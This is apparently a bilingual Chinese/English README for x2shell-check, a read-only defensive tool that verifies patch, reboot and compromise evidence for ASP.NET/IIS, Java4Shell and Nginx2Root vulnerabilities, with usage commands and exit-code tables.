| 历史记录 / History | 区分 Defender 检测、处置及失败，IIS 进程崩溃、WER 与 WAS 故障。离线比对 Sysmon 3、22 和 Security 5156 的域名、目标 IP 和进程。DNS 查询不能说明已建立连接，其他进程命中仅列清单。 | Review Defender detection, action and failure events alongside IIS crashes, Windows Error Reporting and WAS faults. Sysmon 3 and 22 and Security 5156 provide historical domain, IP and process fields for offline matching. DNS alone cannot confirm a connection. Matches from other processes are inventory only. |

`RequestCount` 按漏洞计数。一条请求同时命中两项时，主机 `Counts.Request` 只计一次。`WeakCount` 仅统计孤立特征。`CorrelationCount` 汇总请求后 120 秒内的相关记录、300 秒内的可疑落地文件、任务、排除项变更或载荷告警，以及专项强关联标记。它不代表独立攻击次数。`EvidenceRefs` 和 `Links` 提供索引及时间示例。`Decision.HostLinks` 另列主机行为之间的关联。时间相近无法证明同一请求导致后续行为。

`RequestCount` is per CVE. A request matching both counts once in the host's `Counts.Request`. `WeakCount` records isolated markers only. `CorrelationCount` includes relevant events within 120 seconds of a request, suspicious files, tasks, exclusion changes or payload alerts within 300 seconds, and a strong correlation flag. Several matches can relate to one event. Use `EvidenceRefs` and `Links` for references and sample times, and `Decision.HostLinks` for separate host activity. Timing alone cannot establish causation.

程序在截断报告明细前统计证据。每类最多保留 2,048 个时间点，超过后计数继续累加，同时标注 `TraceScope` 缺口。缺少 W3C、Sysmon 或 Defender 时继续核查其余证据。`LIMITED` 表示覆盖受限，`NO_INDICATORS` 仅限本次范围。普通清单和弱特征本身不提高风险。站点脚本检查区分注释与可执行区，编译缓存检查虚拟路径，报告不包含请求参数或脚本正文。详见[关联条件与限制](design/nemes-local/REVIEW.md)。

Evidence is counted before report details are truncated. Each signal retains up to 2,048 timestamps. Further observations still increment totals and add a `TraceScope` gap. If W3C, Sysmon or Defender is unavailable, the checker uses the remaining evidence. `LIMITED` indicates gaps. `NO_INDICATORS` applies only to this scope. Inventory and weak markers alone do not raise risk. The checker distinguishes code from comments, checks compilation metadata and omits request parameters and script contents from reports. See [correlation criteria and limits](design/nemes-local/REVIEW.md).

在文件读取预算内，程序将近期程序文件、编译清单和受检页面的 SHA-256 与[微软公布的四个样本](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/#december-15-update-indicators-of-compromise-iocs)离线比对。精确匹配要立即保全证据，另行核实执行记录与入侵途径。超出单文件或总读取限制的内容未核验。

Within the file budget, recent programs, compilation metadata and scanned pages are checked offline against four published Microsoft SHA-256 indicators. Preserve exact matches and verify execution and attribution separately. Files beyond the per-file or total budget remain unverified.

**Defender 只读检查 / Read-only Defender checks**

两版先查询本机 `WinDefend` 服务。服务缺失、未运行、已禁用或状态未知时跳过排除项配置检查。只有两次确认运行，才读取本机与组策略注册表中可见的排除项，仅报告分类数量。不启用、启动或重启 Defender，不加载其管理提供程序。可用的 Windows 历史事件单独读取。服务未安装或未运行时，历史日志缺失或留存不足仅影响覆盖度。实际告警、状态查询失败和权限问题仍需复核。

Both editions check the local `WinDefend` service first. Only two checks confirming an active service allow a read of visible exclusion names in the local and Group Policy registry. Reports contain category counts. The checker never enables, starts or restarts Defender or invokes its management provider. Available Windows events are reviewed independently. Missing or short history when the service is absent or inactive limits coverage. Review findings, unknown service status and access failures separately.

`result.json` 的 `DefenderService` 表示服务状态。`DefenderLive` 的 `SKIPPED` 表示跳过，`UNAVAILABLE` 表示配置不可读或受限，`READ` 表示读取了注册表可见项。零项也不能排除云管策略。

In `result.json`, see `DefenderService` for service status. `DefenderLive` distinguishes skipped (`SKIPPED`), unreadable or restricted (`UNAVAILABLE`) and visible registry data read (`READ`). Zero visible entries cannot exclude cloud-managed policy.

**组件适用性 / Component applicability**

以管理员权限确认 W3SVC 和 IIS Web 角色均未安装、无 `w3wp.exe` 工作进程时，`Decision.IIS.PatchState=NOT_APPLICABLE`。没有需复核的线索，且 .NET 更新、文件和重启已核实或该项也不适用时，综合等级为 **通过 / Pass**（退出码 `0`）。历史审计缺口仍会列出。未提权或关键证据不明时不能判为通过。

When an elevated check confirms W3SVC and the IIS Web Server role are absent and no worker is running, the IIS check returns `NOT_APPLICABLE`. With no findings to review, the host can **Pass** (exit code `0`) if .NET updates, files and reboot are verified or .NET is also inapplicable. Historical gaps remain visible. Missing privileges or unresolved prerequisites prevent a pass.

确认没有适用的 .NET Framework 时，`Decision.Framework.PatchState` 和 `Decision.ComponentState` 为 `NOT_APPLICABLE`。没有工作进程时 `RuntimeState` 为 `NO_WORKER`。有工作进程且确认未加载 System.Web 时为 `NOT_APPLICABLE`。仍需独立判断 IIS、入侵线索与采集覆盖。

When the absence of applicable .NET Framework components is confirmed, `Decision.Framework.PatchState` and `Decision.ComponentState` are `NOT_APPLICABLE`. The runtime state is `NO_WORKER` with no workers and `NOT_APPLICABLE` if workers are present and confirmed to have no System.Web loaded. Check IIS, incident indicators and coverage separately.

**IIS 组件、万维网发布服务和 W3C 日志独立判断。** 两版均核对服务管理器、服务注册项、IIS 安装信息和配置，必要时查询 Windows 功能。服务停止仍属于已安装。空站点、关闭 W3C 或日志缺失不会单独改变服务判定。仅有残留配置或证据矛盾时请复核。

**IIS components, W3SVC and W3C logging are checked separately.** Both editions use the service manager, registry, IIS configuration and, where needed, Windows feature records. A stopped service remains installed. Empty sites and disabled or missing logs do not establish service absence. Review conflicting evidence or residual configuration.

W3C 是日志格式。程序从 IIS 配置读取开关、继承和集中日志设置。已安装 IIS Web 服务时，即使没有产生任何 W3C 文件、仅输出到 ETW 或关闭日志，也要核查并安装缺失的适用安全更新。已核实覆盖的更新无需重复安装。日志缺失会影响入侵排查。

W3C is a logging format. The checker reads site settings, inherited defaults and central logging configuration. An installed IIS web server still needs applicable missing security updates when no W3C files exist, only ETW is used or logging is disabled. Verified updates need no repeat installation. Missing logs can limit incident analysis.

`W3CEnabled` / `Sites[].W3CEnabled` 记录有效配置，未知时为 `null`。These fields reflect the effective setting. Unknown settings are `null`. `W3CState` distinguishes `ENABLED`, `MIXED`, `DISABLED`, `NON_W3C`, `NO_SITES`, `UNKNOWN` and `NOT_APPLICABLE`.

JSON 中的 `IISInstalled`（组件）、`WebServiceInstalled`（W3SVC）和 `WebRoleInstalled`（按需查询的 Web 服务器功能）均以 `null` 表示未核实。`IISEvidence` 列出识别依据，`W3CLogging` 单列日志配置。

In JSON, `IISInstalled` covers components, `WebServiceInstalled` covers W3SVC, and `WebRoleInstalled` records the Web Server feature when queried. A null value indicates uncertainty. See `IISEvidence` for sources and `W3CLogging` for logging configuration.

| 标识 / Code | 中文判读 | English |
| --- | --- | --- |
| `PATCHED` | 该项更新与生效条件已核实，另查历史入侵 | Update and activation verified. Review prior activity separately. |
| `NOT_APPLICABLE` | 已确认该项组件未安装，独立核对另一项 | Component confirmed absent. Assess the other CVE independently. |
| `VULNERABLE_UNPATCHED` | 组件或系统版本低于修复基线，按产品核对适用更新 | A component or OS version is below baseline. Verify applicable updates. |
| `PATCHED_PENDING_RESTART` | 更新安装晚于本次启动，安排整机重启后复查 | Update installed after boot. Reboot the host and recheck. |
| `PATCHED_STALE_WORKER` | .NET 磁盘已达标，工作进程有旧版本加载记录，按 PID、路径和 Sysmon 7 复核 | Older .NET code loaded despite fixed files. Check the PID, path and Sysmon 7. |
| `UNKNOWN` | 证据不足或冲突，按缺口说明补证 | Evidence is missing or inconsistent. Review the gaps. |
| `VERIFIED` / `PENDING` | 该项所需的整机重启已确认 / 更新在启动后安装 | Required reboot verified / update installed after boot. |
| `NOT_REQUIRED` | 符合条件的 IIS 热补丁无需重启 | Eligible IIS hotpatch with no reboot required. |
| `FIXED` / `OLD` | 核对 .NET 磁盘与加载版本是否达到基线 | File or loaded version meets / falls below the .NET baseline. |
| `Inventory` / `Incident` | 清单记录 / 关联入侵线索 | Inventory item / correlated indicators requiring urgent review. |

CSV 中英文列按列名汇总，英文列以 `EN_` 开头。JSON 的 `Decision.Framework`、`Decision.IIS` 和 `Decision.HttpSys` 各自包含 `PatchState`、`Restart`、`ApplicableKBs`、`EvidenceKBs`、`Minimum`、`Version` 及双语建议。兼容字段 `Decision.PatchState`、顶层 `Restart` 和 `Updates` 仅适用于 .NET。综合结论读取 `Decision.Risk`、`Decision.RiskEn` 和 `Decision.ExitCode`。

Use CSV column names for aggregation. English columns start with `EN_`. In JSON, read the fields above under `Decision.Framework`, `Decision.IIS` and `Decision.HttpSys` for each vulnerability. The original `Decision.PatchState`, root `Restart` and `Updates` cover .NET only. Read `Decision.RiskEn` and `Decision.ExitCode` for the overall result. See `SummaryEn`, `LabelsEn`, `GapGuide[].NextStepEn` and `Findings[].RuleEn` for English details.

**重启核对 / Reboot verification**

打开“更新与重启依据”，按 KB 对照上次启动时间、QFE 本地安装日期和 Windows 更新事件。CBS 和 WU 标志仅供系统维护参考，不能单独证明该补丁待重启。安装与启动顺序分别见 `Updates[].BootRelation`（.NET）、`IISUpdates[].BootRelation`（IIS）和 `HttpSysUpdates[].BootRelation`（HTTP.sys）。

Compare each KB with the last server boot in **Update and reboot evidence**. CBS and WU flags apply to the whole system. They cannot identify which update needs a reboot. Check `Updates[].BootRelation` for .NET, `IISUpdates[].BootRelation` for IIS and `HttpSysUpdates[].BootRelation` for HTTP.sys.

在相关更新行中，`InstallOutcome` 为 `FAILED` 表示安装失败且未检出当前安装登记，`FAILED_REVIEW` 表示失败后结果待核实，`ROLLED_BACK` 表示已卸载或回退，`RECOVERED` 表示失败后已有成功证据。按 `FailureKB`、`FailureUtc` 和可用的 `FailureCode` 定位原记录。是否生效仍看对应漏洞的 `PatchState` 和 `Restart`。

For affected updates, `InstallOutcome` distinguishes a failed installation with no current registration (`FAILED`), an unresolved failure (`FAILED_REVIEW`), removal or rollback (`ROLLED_BACK`) and subsequent success (`RECOVERED`). Use `FailureKB`, `FailureUtc` and any `FailureCode` to locate the event. Check `PatchState` and `Restart` for the relevant CVE to verify activation.

每项适用更新都需核实当前安装登记。历史成功事件不能单独证明仍已安装。对 Server 2019、2022 的已知汇总更新，可用总包事件辅助定位，单凭总包事件和子包同日登记无法确定子包与重启的先后顺序。Server 2016 构建 14393 识别 KB5143581 对 KB5134786 的更新关系，.NET 4.8 仍单独检查。检查最新安装、后续失败或重试、系统启动记录顺序及来源冲突。只有日期时，安装时间留空。缺少本轮事件 19 时，查看 `Precision` 确认是否有 CBS 或组件维护（`Servicing`）补证。

Check each applicable update against current registration. A historical success alone is insufficient. On Server 2019 and 2022 a bundle identifies a candidate update. Same-day child registration and a bundle event alone cannot establish installation order. On build 14393, KB5143581 can cover KB5134786. Verify .NET 4.8 separately. The check accounts for later retries, failures, record order and conflicts. Date-only records have no synthetic timestamp. When event 19 is missing for this attempt, check `Precision` for corroboration from `CBS` or `Servicing`.

**QFE 未提供可用日期时**，只有本机清单确认当前已安装、最近的事件 43 和 19 直接匹配同一 KB、更新标识及修订号、记录号和时间顺序一致，且成功早于整机启动时，才用这对事件确认已重启。采集不全、证据冲突、后续失败或重试都会阻止这项判断。QFE 原日期缺失时仍留空。对于月日顺序有歧义的日期，只在发布日期至采集日之间有唯一合理读法时才采用。

**If QFE has no usable date**, the checker requires current QFE registration and a matching latest start (43) and success (19) for the exact KB, update ID and revision. Record IDs and timestamps must increase, and success must precede boot. Incomplete collection, conflicts, subsequent failures or retries prevent this fallback. A missing QFE date stays blank. Ambiguous numeric dates are resolved only when exactly one interpretation falls between release and collection.

| 依据 / Evidence | 判读 / Interpretation |
| --- | --- |
| `BEFORE_BOOT` | 已核实安装完成时间早于启动，或仅有的安装日期早于启动日。 / Installation completed before boot, or the only available installation date precedes the boot date. |
| `AFTER_BOOT` | 事件 43 与 19 按 KB、更新标识和修订号配对，均晚于启动。 / Matched installation start and success events both occurred after boot. |
| `DATE_AFTER_BOOT`、`BUNDLE_ONLY`、`REGISTRATION_UNDATED` | 只有晚于启动日的日期、只有总包事件，或缺少安装日期和有效的启动前配对事件。均需复核。 / Verify the installation timeline for a later date without a start event, bundle-only evidence or an undated registration without a valid pre-boot pair. |
| `SAME_DAY`、`UNPAIRED`、`ACROSS_BOOT` | 只有同日日期、启动后补记成功且缺少匹配开始记录，或安装跨越启动。请核实更新历史。 / Check update history if only a same-day date is available, a post-boot success lacks a matching start, or installation spanned the reboot. |
| `START_ONLY` | 仅见事件 43，未核实本轮安装完成。请核对同一 KB 的组件维护记录。 / Only event 43 is available for this attempt. Check servicing records for that KB to verify completion. |
| `CONFLICT`、`TIME_UNKNOWN` | 失败未解决、更新已回退、记录矛盾或时间缺失时，需复核。 / Review unresolved failures, rollbacks, conflicting records or missing timestamps. |

| 退出码 / Code | 结果 / Result | 处置 / Action |
| --- | --- | --- |
| 5 | 紧急 / Critical | 关联事件或已知恶意哈希命中，保全证据并应急复核。Preserve evidence and investigate correlations or malicious hashes. |
| 1 | 高危 / High | IIS Web 服务已安装，存在低版本组件或系统。核对并修复。Verify and update outdated components or Windows on the IIS host. |
| 6 | 警告 / Warning | 无 W3SVC，.NET 组件低于基线。核对其他宿主。Check other hosts of the outdated ASP.NET runtime. |
| 4 | 较高 / Elevated | 核对重启顺序或旧版模块加载。Check reboot order or an older module still loaded. |
| 2 | 补丁修复完成，入侵线索待核实 / Patching complete, intrusion indicators need review | 核对日志、终端告警和变更记录。Review logs, endpoint alerts and change records. |
| 2 | 待核实 / Needs review | 核实适用范围、安装及重启证据，按提示补证。Check applicability, installation and reboot evidence. Follow the guidance for any missing evidence. |
| 0 | 通过 / Pass | 未安装 IIS Web 服务，.NET 已达标或不适用，未见需复核线索。Windows IIS absent, .NET verified or inapplicable and no alerts. |
| 0 | 已修复 / Patched | IIS 主机适用更新及审计证据符合要求，范围内未见异常。Applicable updates and required audit checks verified on the IIS host. Review external history separately. |
| 3 | 运行失败 / Incomplete | 核对 Windows 环境、程序位数、目录和权限。Check Windows, architecture, folder and access rights. |

**检查范围 / Coverage**

`FileCoverage` 和“缺口”页列出已计算哈希、普通程序超出 8 MiB、总预算不足、页面或可疑文件过大、W3C 未记录查询字段的计数。最后一项按日志行计。仅有普通程序超出默认大小或可选查询字段缺失时，`CoverageState` 为 `LIMITED`。这两项不计入可疑线索，也不单独推翻已核实的修复。无文件、日志损坏、预算耗尽等其他缺口仍需复核。

`FileCoverage` and the Gaps view show how many files were hashed, excluded by the 8 MiB program limit, skipped due to the total budget, or too large for content inspection. The last counter measures W3C rows without query logging. The program size limit and missing optional query field indicate partial coverage. Neither alone creates a finding or invalidates verified remediation. Review other gaps such as missing or malformed logs and exhausted budgets.

**判读边界**

- .NET Framework 3.5 和 4.x 可以共存。两种工具分别检查 CLR 2 和 CLR 4 的 System.Web.dll。任一分支低于适用基线就会报告，缺少已安装分支的证据时不会给出已修复结论。IIS 应用池的 v4.0 和目录名 v4.0.30319 不能确定实际 4.x 版本。优先读取注册表 Release。仅当没有 Release、Full 已安装且 Version 明确为 4.0 时，才识别为原版 4.0。当前基线未覆盖原版 4.0，需单独核实。
- .NET Framework 3.5 and 4.x can coexist. Both tools check System.Web.dll for CLR 2 and CLR 4 separately. A below-baseline version on either branch is reported. Missing evidence for an installed branch prevents a patched verdict. The IIS v4.0 setting and v4.0.30319 directory are shared across 4.x releases. The registry Release value takes precedence. Original 4.0 requires an installed Full profile with an explicit 4.0 version and no Release value. It has no matching patch baseline and needs review.
- 退出码 6 从 v1.2.0 起用于警告，请同步更新汇总规则。综合等级会优先保留关联入侵线索，即使采集时服务已卸载。单独的组件版本不能证明可从网络利用。
- **普通清单不计入风险。** 近期文件变更、工具进程名、一般账户或计划任务变更、未读取到嵌入证书等单项信息在 HTML 中折叠展示。清单超出明细上限时，优先保留风险线索。JSON 的 `Counts.Inventory` 和 `InventoryOmitted` 分别记录总数和省略条数。
- 进程判定结合父进程、执行路径和参数特征，命令行不写入报告。进程名和编号相同且时间相差不超过 2 秒的重复风险记录合并计数。日志区分路径和查询文本，单独的搜索词或引号换行不报警。脚本检查结合文件类型、实际调用特征和附近的输入或解码操作。规则可能漏掉间接调用，仍需结合终端审计复核。
- 按 [MSRC 2026 年 12 月 CVRF](https://api.msrc.microsoft.com/cvrf/v3.0/cvrf/2026-Dec) 的 12 月 16 日快照匹配具体产品、KB 和文件版本。支持 Server 2016、2019、2022、2025 等列明组合。Server 2008、2008 R2 等缺基线的组合保留未知。后续替代更新需复核，相应 KB 未检出不能单独证明漏补。
- 对运行中的 `w3wp.exe`，将磁盘版本和本次开机、进程启动后同 PID、同路径的 Sysmon 7 加载版本分列。同一模块同时有新旧版本、缺失加载记录、进程权限不足或无法枚举时保留未知。没有运行的工作进程会单独注明。
- 读取 IIS W3C、HTTPERR、Security、Sysmon、Defender 事件，以及近期文件、计划任务、全局模块和排除项。脚本内容特征和日志规则用于筛查，单项命中需复核。嵌入证书仅提取主体，未联网验证信任链。依照[微软应急指导](https://www.microsoft.com/en-us/security/blog/2026/12/11/critical-asp-net-iis-vulnerabilities-exploitation-mitigation-microsoft-defender-guidance/)，整机重启后复查。疑似入侵时评估 MachineKey 泄露与轮换，脚本不提取密钥。
- 默认 `-Days 30`，每类日志 `-MaxLogMB 256`，每组事件 `-MaxEvents 20000`，文件扫描及每类日志目录各 `-MaxFiles 50000` 个目录项，保留 `-MaxFindings 300` 条明细。内容读取总计 128 MiB、单文件 8 MiB。软时限 `-TimeLimitSeconds 300`，系统查询可能延迟返回。只使用本机固定盘，跳过共享路径、重解析点及压缩日志。达到上限、缺失审计或出现日志空档会在报告中提示。

Windows 上用 `cargo test --locked --bin x2shell-check nemes_local` 运行原生模块测试。集成测试在移走独立脚本后构建 EXE。运行时将 `PATH` 和 `PSModulePath` 指向空目录，再用安全事件 4688 检查 EXE 有无子进程。测试框架用 PowerShell 管理一次性虚拟机中的 IIS 并对比两份报告。

Run `cargo test --locked --bin x2shell-check nemes_local` on Windows for native tests. The integration job moves the standalone script out of the source tree before building. It runs the EXE with empty search directories and checks Security event 4688 for child processes. PowerShell manages the disposable test environment and compares results.

离线回归命令为 `.\tests\check-nemesiis.ps1`，使用模拟数据验证重启顺序、旧版本加载、正常进程与文件等情况。[Windows Server 2022、2025 集成测试](.github/workflows/nemesiis-windows.yml) 在一次性 GitHub 托管虚拟机中卸载和安装 IIS 角色，验证未安装 Web 服务、关闭 W3C、空闲进程、普通文件及双语报告。测试还会开启进程创建审计，通过本机回环地址访问普通 ASP.NET 页面，用安全事件 4688 核实正常编译进程。**请勿在业务主机运行集成测试**。批量下发前仍应在代表性环境验证补丁实际安装和重启流程。

Use `.\tests\check-nemesiis.ps1` for offline tests with simulated update timelines. Only run the integration suite on a disposable GitHub-hosted Windows Server VM. It removes and installs the IIS role, enables process creation auditing and requests a local ASP.NET page over loopback to verify normal compilation against Security event 4688. Validate actual patch installation and reboot procedures in a representative environment before a broad rollout.

### 可选 PHP 命令采集

```bash
# 调用 PATH 中的 PHP/FPM 程序查询版本，并读取 PHP CLI 的选定配置
x2shell-check collect --php-command > host-report.json

# 指定实际使用的 PHP CLI 路径
x2shell-check collect --php-command --php-binary /opt/php/bin/php > host-report.json

# 配置文件开启时，也可在命令行显式关闭
x2shell-check collect --options collector.options.example.json --php-command=false > host-report.json
```

`--php-command` 默认关闭，独立于中间件采集。`--php-binary` 需要同时开启此选项，接受存在的绝对文件路径；不指定时检查常见 PHP/FPM 程序并去重，最多 16 个。版本查询使用 `-n -v`；CLI 配置使用 `-r` 读取选定 INI 项、SAPI、版本、PHP 程序及加载的 INI 文件路径，不调用 phpinfo 或输出环境。FPM 不执行 CLI 配置脚本。PHP-FPM 的中间件版本查询也受此开关控制。

PHP 命令所得配置始终标为 `cli_only`，不能证明 Web/FPM、容器或全部后端实例的配置与补丁状态。外部命令超时 10 秒，保留输出最多 24 KB。不读取进程环境或完整命令行，报告未签名，业务关联由提交人指定。

### Java4Shell 主机核验

```bash
x2shell-check collect --java-command > host-report.json
```

`--java-command` 默认关闭且独立于 PHP 与中间件选项。开启后读取当前命名空间可见的 CPU flags、JVM 进程映射和 JDK 元数据。只在显式使用 `--java-path` 时执行指定 Java 启动器的 `-version`。显式查询时清除采集器自身的 `JAVA_TOOL_OPTIONS`、`JDK_JAVA_OPTIONS` 与 `_JAVA_OPTIONS`。诊断附加需单独开启 `--java-attach`。

候选必须分层核对：HotSpot/GraalVM、公开受影响版本范围、x86-64、当前节点可见的 `avx512f`/`avx512bw`/`avx512vbmi`/`bmi2`，以及服务实际使用的 Base64 intrinsic/JIT 条件。采集器新启动进程观察到的默认参数不代表运行服务；命令行没有相关参数也不代表环境变量或参数文件未设置。当前节点硬件不适用只说明当前放置，迁移后必须重新采集。

程序不执行公开触发器。输出只使用“候选”“当前节点不适用”“达到公开修复基线”或“未知”，并保留 `patch_verified=false`、`exploitability_confirmed=false`。首个公开修复基线为 17.0.21.1、21.0.13.1、25.0.5.1、27.0.1.1；厂商回补和捆绑 JDK 应以各自公告为准。升级后还要重建容器并重启全部实例。

#### 独立 Bash 检查脚本

可以将 `scripts/check-java4shell.sh` 单独拷贝到 Linux 主机。它需要 Bash 4.4+ 和常见 GNU 工具，无需 Python 或编译。

```bash
# 采集磁盘安装、运行映像和操作系统可见的 CPU 特性
bash scripts/check-java4shell.sh

# 用业务 JVM 的运行账号读取生效参数，并增加一个嵌入式 JRE 搜索目录
bash scripts/check-java4shell.sh --jcmd --root /opt/my-service

# 将指定 Java 加入磁盘搜索，并将 JSON 汇总单独保存
bash scripts/check-java4shell.sh --json --java-path /opt/jdk/bin/java > java4shell.json
```

脚本从 `/proc/cpuinfo` 检查所有可见逻辑 CPU。开启 `--jcmd` 后，使用当前 `PATH` 里的 `jcmd` 读取 JVM 生效参数，必要时会启动 HotSpot 的诊断监听器。默认输出 TSV。使用 `--json` 时，stdout 只写 JSON 汇总，TSV 证据写到 stderr。`--java-path` 会解析符号链接，并优先扫描目标 `bin/java` 所属的 JDK/JRE。`--root` 指定的目录也优先于系统默认目录。退出码 `0` 表示已排除影响或已确认缓解，`1` 表示存在受影响 JVM，`2` 表示用法或依赖错误，`3` 表示证据不足，`4` 表示有符合条件但未关联到运行中 JVM 的安装。检查思路参考两个上游项目和相应厂商公告。[Bash 检查器](https://github.com/ubitquity/cve-2026-114938-java4shell-remediation) · [Python 检查器](https://github.com/Mahgal/java4shell-check) · [Oracle 安全公告](https://www.oracle.com/security-alerts/cspunov2026.html)

需要逐资产报告时，可单独运行增强版 `scripts/x2shell-check.sh`。它增加了厂商和产品证据、容器线索以及 JSON/CSV 明细。运行进程以 `/proc` 映射为准，未验证的磁盘安装最多给出 `potential`，对于疑似受影响的运行 JVM，缺少生效参数时保留 `unknown`。

```bash
bash scripts/x2shell-check.sh --jcmd --json > java4shell-details.json
bash scripts/x2shell-check.sh --demo --json
```

增强版退出码为 `0`（没有命中门禁且证据足够）、`1`（命中 `--fail-on`，默认含 `affected,potential`）、`2`（参数或 I/O 错误）、`3`（证据不足）。`--jdk` 指定要盘点的运行时目录。`--java-path` 会执行指定程序的 `-version`，请传入可信 Java 程序。`--jcmd` 从当前 `PATH` 查找诊断工具，并可能启动 HotSpot 诊断监听器。

增强版使用已核实的厂商和完整构建号识别修复。已识别为 Oracle Java SE 的 `.1+4` 构建会匹配修复规则，只有短版本时仍需核对完整构建。默认扫描保留未经证实的运行中 JVM 为 `unknown`。`--assume-flags-effective` 可按明确的启动参数进行估算，并在报告中标明估算。确认缓解只需一项明确证据，确认未缓解需要同时确认 Base64 intrinsic 已启用且 AVX 级别为 3。`jcmd` 已返回部分参数时，报告保留实测证据不足的结论。

当 `maps` 与磁盘设备号不同、inode 相同时，增强版尝试用 `map_files` 核对实际映射对象与磁盘文件。若因权限限制无法补证，进程保留 `potential`，磁盘安装仍单列。 JSON 进程条目的 `identity_confidence=weak` 表示文件身份尚未核实。`disk_evidence` 单独保存磁盘版本、厂商、产品和构建判定，CSV 在末尾追加对应列。进程的 `version` 保留给运行构建证据。开启 `--jcmd` 时，JVM 自报的完整构建号单独记录。它与磁盘构建冲突时返回 `unknown`，构建号一致也不会单独触发文件去重。只有文件身份已核实且版本无冲突时才去重。

增强版 JSON 的 `coverage` 记录 `--root-depth` 上限、达到深度边界的目录数、递归扫描出错的根目录数和读取失败的进程映射数。达到深度边界表示该目录以下没有搜索。若未命中门禁，覆盖不足会返回退出码 `3`。`candidate` 是 JSON 和 CSV 中的 `build_assessment` 值，`--fail-on` 匹配最终的 `status`。运行 `bash tests/x2shell-check.sh` 可验证构建规则和覆盖报告。

### 一次盘点 Java、NGINX 和 Apache

```bash
# 无参数时自动盘点三类运行进程和常见安装目录
bash scripts/x2shell-check.sh

# 批量采集用一个 JSON 对象，包含三类结果和专项退出码
bash scripts/x2shell-batch.sh
```

批量版固定自动发现范围、JSON 输出和默认风险门禁。维护时编辑 `scripts/x2shell-check.sh`，再用 `python3 scripts/generate-batch.py` 生成批量版。目标机器运行脚本只需 Bash 和常见系统工具。

在 macOS 上，Bash 仍会盘点可见的 Java 安装和启动器线索；依赖 Linux `/proc` 的 NGINX 与 Apache 主机专项会标记为不可采集。

默认读取本机文件和启动线索。JVM 生效参数需要显式加 `--all --jcmd`，必要时 HotSpot 会打开诊断监听器。原有 Java 专项参数仍可用，例如 `--java4shell --json`，已存在的 `--json` 也继续输出 Java 专项格式。Apache 部分列出本机可见的进程和二进制版本。批量模式退出 `1` 表示 Java、NGINX 或 Apache 命中风险门禁，`3` 表示证据不完整，`2` 表示用法或采集错误。

Java4Shell 以服务实际运行的 JVM 为准。通过 `--apps` 匹配的目录名只提供待核验的应用线索，报告中的 `evidence: "directory_name"` 表示这条证据的来源。

### Nginx2Root 主机与 HTTP 响应核验

```bash
# Bash 单文件
bash scripts/x2shell-check.sh --nginx2root --json
bash scripts/x2shell-check.sh --nginx2root --nginx-path /opt/nginx/sbin/nginx

# Rust 主机采集
x2shell-check collect --nginx2root > nginx-report.json
x2shell-check collect --nginx2root --nginx-path /opt/nginx/sbin/nginx > nginx-report.json
x2shell-check collect --nginx2root --java-command --java-attach > host-report.json
```

Nginx2Root 核验逐项给出五个 NGINX CVE 的上游版本参考。主机模式读取当前命名空间可见的 NGINX 进程映像和常见磁盘安装，输出版本、文件身份关联和 SCTP 可见性。SCTP 可见性不能确认内核补丁状态。Bash 模式返回 `1` 表示命中上游受影响范围，`3` 表示没有足够的版本或覆盖证据，`2` 表示参数错误。版本范围与已知修复分支来自 [NGINX 官方公告](https://nginx.org/en/security_advisories.html) 和 [CERT-EU 公告](https://cert.europa.eu/publications/security-advisories/2026-022/)。

报告的版本参考仅适用于本专项五个 CVE。同批其他公告项目仍应单独核验，包括 CVE-2026-118899、CVE-2026-125283、CVE-2026-120967、CVE-2026-123640 和 CVE-2026-120993。配置覆盖布尔值使用 `coverage.configuration_evidence_incomplete`，旧字段 `coverage.configuration_incomplete` 保留为同义字段。`summary.configuration_incomplete` 统计配置读取不完整的 CVE 条目。

Bash 和 Rust 都检查标准路径中的磁盘配置线索，包括 HTTP/2、HTTP/3/QUIC、上游代理、resolver、mirror/SSI 和邮件代理。磁盘指令可能尚未加载，多个文件的指令也可能属于不同站点。Bash 可用可重复的 `--nginx-config FILE` 检查非标准路径。SCTP 禁载配置只报告为线索。可用时 Bash 读取 dpkg/RPM 软件包元数据，Rust 在 `--package-audit` 下读取。软件包回补仍按对应发行版公告核对。

Rust 的 `--middleware` 同时包含 Nginx2Root 和 Apache 等中间件盘点。网页扫描从现有响应的 `Server` 头读取版本，并记录该次连接实际使用的协议。对于 CVE-2026-123007，版本命中披露范围且观察到 HTTP/2 时，`nginx2root.http2_screening` 提示优先核验。版本或协议证据不足、命中挑战页或发现代理/CDN 响应头时，结果会说明原因。协议只反映扫描器到响应端的这次连接。实际处理 HTTP/2 的实例、模块配置和发行包回补需要通过主机证据核实。

Rust `--java-command` 交叉核对当前节点的 CPUID 和 `/proc/cpuinfo`，并核验 JVM 映射身份及磁盘构建证据。`--java-attach` 显式读取同用户 JVM 的生效参数和自报构建，可能启动 HotSpot 诊断监听器或造成短暂停顿。运行构建与磁盘构建有冲突时保留未知。

本项目的 Nginx2Root 检查用于防御性巡检。网页扫描依据常规 HTTP 响应中的版本与协议线索，主机巡检读取运行映像、软件包和配置证据。项目不包含或运行漏洞利用 PoC，也不发送漏洞触发载荷。文档中的 `offline-poc` 使用合成报告验证裁决规则。CVE-2026-123007 的影响范围、修复版本和升级依据见 [NGINX 官方安全公告](https://nginx.org/en/security_advisories.html)。

Nginx2Root 检查项参考了研究披露、官方公告和两个只读检查器。版本边界以 NGINX 官方公告为准。[Xint 研究](https://xint.io/blog/nginx2root-remote-code-execution) · [The DevOps Daily 检查器](https://github.com/The-DevOps-Daily/nginx2root-check) · [TimTheBeastNL 检查器](https://github.com/TimTheBeastNL/nginx2root)

### Rust 三专项批量采集

```bash
x2shell-check collect --all > host-report.json
x2shell-check collect --all --fail-on-risk > host-report.json
```

两条命令都先输出 Rust 主机报告。启用 `--fail-on-risk` 后，版本门禁命中返回 1，仅有证据不足返回 3。可同时查看 `audit.risk_gate_hit`、`audit.evidence_incomplete` 和各专项 `audit.exit_codes`。配置未归属或未读全有独立字段。

Bash 和 Rust CLI 的整次巡检默认均为 120 秒。Bash 可在脚本顶部修改 `SCAN_TIMEOUT`，Rust 可传 `--scan-timeout 秒数`。超时会终止采集进程组，返回 3，JSON 模式输出 `coverage.scan_timed_out: true` 的不完整报告。Java 进程映射每次最多读取 8 MiB，专项总计最多读取约 64 MiB，包括身份复核。显式 Java 版本查询的输出上限为 64 KiB，超限时该运行时标记为未知。

Rust 主机采集支持重复指定 `--nginx-config` 和 `--apache-config`，并支持 `--apache-path`。Java 运行时盘点可用 `--java-jdk`、`--java-root`、`--java-root-depth`、`--java-pid`、`--java-processes-only` 或 `--java-no-processes` 控制范围。

